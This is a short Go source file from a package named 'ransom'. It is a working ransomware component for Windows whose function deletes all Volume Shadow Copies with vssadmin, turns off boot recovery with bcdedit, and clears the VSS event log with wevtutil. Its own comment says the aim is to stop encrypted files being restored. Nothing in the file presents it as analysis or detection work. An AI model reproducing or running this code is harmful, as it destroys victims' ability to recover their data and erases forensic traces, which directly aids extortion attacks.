//go:build windows

package ransom

import (
	"context"
	"os/exec"
	"strings"
)

// disableRecoveryPlatform destroys shadow copies and disables Windows
// automatic repair so encrypted files cannot be restored from local snapshots.
// Best effort: each command's failure is recorded, not fatal.
func disableRecoveryPlatform(ctx context.Context) (actions []string, errs []string) {
	commands := [][]string{
		{"vssadmin.exe", "delete", "shadows", "/all", "/quiet"},
		{"bcdedit.exe", "/set", "recoveryenabled", "No"},
		{"wevtutil.exe", "cl", "Microsoft-Windows-VSS/Operational"},
	}
	for _, argv := range commands {
		out, err := exec.CommandContext(ctx, argv[0], argv[1:]...).CombinedOutput()
		detail := strings.TrimSpace(string(out))
		if err != nil {
			errs = append(errs, strings.Join(argv, " ")+": "+detail+": "+err.Error())
			continue
		}
		actions = append(actions, strings.Join(argv, " "))
	}
	return actions, errs
}
